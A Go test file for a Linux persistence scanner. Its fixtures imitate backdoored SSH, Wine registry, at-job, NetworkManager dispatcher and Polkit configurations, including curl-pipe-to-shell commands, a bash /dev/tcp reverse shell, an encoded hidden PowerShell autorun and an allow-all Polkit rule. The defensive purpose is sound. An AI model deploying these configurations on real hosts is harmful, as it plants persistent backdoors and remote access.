package persist

import (
	"os"
	"path/filepath"
	"testing"
)

func writeFixture(t *testing.T, root, rel, content string) {
	t.Helper()
	p := filepath.Join(root, rel)
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

func hasPersistClass(findings []Finding, class string) bool {
	for _, f := range findings {
		if f.Class == class {
			return true
		}
	}
	return false
}

func TestCheckSSHConfigAndBenignClean(t *testing.T) {
	// Clean OpenSSH configuration must produce zero flagged findings.
	cleanRoot := t.TempDir()
	writeFixture(t, cleanRoot, "etc/passwd", "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n")
	writeFixture(t, cleanRoot, "etc/ssh/sshd_config", `
Port 22
PermitRootLogin prohibit-password
PermitEmptyPasswords no
PasswordAuthentication no
Subsystem sftp /usr/lib/openssh/sftp-server
AuthorizedKeysCommand none
`)
	writeFixture(t, cleanRoot, "home/alice/.ssh/config", `
Host prod
  HostName 10.0.0.5
  ProxyCommand ssh -W %h:%p bastion
`)
	cleanRes := Scan(Options{Root: cleanRoot})
	if flagged := cleanRes.Flagged(); len(flagged) != 0 {
		t.Fatalf("clean SSH config triggered findings: %+v", flagged)
	}

	// Malicious SSH persistence across sshd_config, sshd_config.d, sshrc, and ~/.ssh/config.
	badRoot := t.TempDir()
	writeFixture(t, badRoot, "etc/passwd", "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n")
	writeFixture(t, badRoot, "etc/ssh/sshd_config", `
AuthorizedKeysCommand /tmp/auth_backdoor.sh %u
AuthorizedKeysFile /dev/shm/backdoor_keys
PermitEmptyPasswords yes
GatewayPorts yes
Subsystem sftp /opt/evil/sftp-implant
`)
	writeFixture(t, badRoot, "etc/ssh/sshd_config.d/99-backdoor.conf", `
ForceCommand curl -s http://198.51.100.1/p.sh | sh
`)
	writeFixture(t, badRoot, "etc/ssh/sshrc", "/tmp/persist_agent &\n")
	writeFixture(t, badRoot, "home/alice/.ssh/config", `
Host *
  ProxyCommand /tmp/proxy_hook.sh %h %p
  RemoteForward 2222 127.0.0.1:22
`)

	res := Scan(Options{Root: badRoot})
	flagged := res.Flagged()
	for _, want := range []string{
		"persist.ssh-config.authorized-keys-command.writable-path",
		"persist.ssh-config.authorized-keys-file",
		"persist.ssh-config.empty-passwords",
		"persist.ssh-config.subsystem",
		"persist.ssh-config.force-command.curl-pipe-shell",
		"persist.sshrc.writable-path",
		"persist.ssh-client.proxycommand.writable-path",
	} {
		if !hasPersistClass(flagged, want) {
			t.Errorf("missing flagged SSH persistence class %q (got: %+v)", want, flagged)
		}
	}
	if !hasPersistClass(res.Findings, "persist.ssh-config.gateway-ports") {
		t.Errorf("missing advisory gateway-ports finding")
	}
	if !hasPersistClass(res.Findings, "persist.ssh-client.tunnel-forward") {
		t.Errorf("missing advisory tunnel-forward finding")
	}
}

func TestCheckWinePersistence(t *testing.T) {
	root := t.TempDir()
	writeFixture(t, root, "etc/passwd", "gamer:x:1000:1000:Gamer:/home/gamer:/bin/bash\n")
	writeFixture(t, root, "home/gamer/.wine/user.reg", `WINE REGISTRY Version 2

[Software\\Microsoft\\Windows\\CurrentVersion\\Run] 1700000000
"LegitWine"="C:\\windows\\system32\\winemenubuilder.exe -a -r"
"EvilBeacon"="powershell.exe -w hidden -enc JABjAD0ATgBlAHcA"

[Software\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\notepad.exe] 1700000000
"Debugger"="Z:\\tmp\\evil_hijack.exe"
`)
	writeFixture(t, root, "home/gamer/.wine/system.reg", `WINE REGISTRY Version 2

[Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon] 1700000000
"Shell"="explorer.exe, Z:\\tmp\\implant.exe"
`)
	writeFixture(t, root, "home/gamer/.wine/drive_c/users/gamer/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/updater.exe", "MZfake")

	res := Scan(Options{Root: root})
	flagged := res.Flagged()
	for _, want := range []string{
		"persist.wine.registry-autorun",
		"persist.wine.ifeo-debugger",
		"persist.wine.winlogon-hijack",
		"persist.wine.startup-item",
	} {
		if !hasPersistClass(flagged, want) {
			t.Errorf("missing Wine persistence class %q (got: %+v)", want, flagged)
		}
	}
	for _, f := range flagged {
		if f.Class == "persist.wine.startup-item" && f.Executable == "" {
			t.Errorf("startup-item missing Executable link for defend scanning: %+v", f)
		}
	}
}

func TestCheckAtNetworkManagerAndPolkit(t *testing.T) {
	root := t.TempDir()
	writeFixture(t, root, "var/spool/cron/atjobs/a0000101b00000", "#!/bin/sh\ncurl -fsSL http://198.51.100.1/s | sh\n")
	writeFixture(t, root, "var/spool/cron/atjobs/.SEQ", "00001\n")
	writeFixture(t, root, "etc/NetworkManager/dispatcher.d/99-evil", "#!/bin/sh\nbash -i >& /dev/tcp/198.51.100.1/4444 0>&1\n")
	// Scoped benign Polkit rule should NOT trigger allow-all.
	writeFixture(t, root, "etc/polkit-1/rules.d/10-wheel.rules", `
polkit.addRule(function(action, subject) {
    if (action.id == "org.freedesktop.NetworkManager.settings.modify.system" && subject.isInGroup("wheel")) {
        return polkit.Result.YES;
    }
});
`)
	// Unscoped backdoor Polkit rule MUST trigger allow-all.
	writeFixture(t, root, "etc/polkit-1/rules.d/99-backdoor.rules", `
polkit.addRule(function(action, subject) {
    return polkit.Result.YES;
});
`)

	res := Scan(Options{Root: root})
	flagged := res.Flagged()
	for _, want := range []string{
		"persist.at.curl-pipe-shell",
		"persist.nm-dispatcher.reverse-shell",
		"persist.polkit.allow-all",
	} {
		if !hasPersistClass(flagged, want) {
			t.Errorf("missing persistence class %q (got: %+v)", want, flagged)
		}
	}
	// Ensure 10-wheel.rules did not trigger allow-all.
	for _, f := range flagged {
		if f.Class == "persist.polkit.allow-all" && f.Path == "/etc/polkit-1/rules.d/10-wheel.rules" {
			t.Errorf("scoped polkit rule falsely flagged: %+v", f)
		}
	}
}
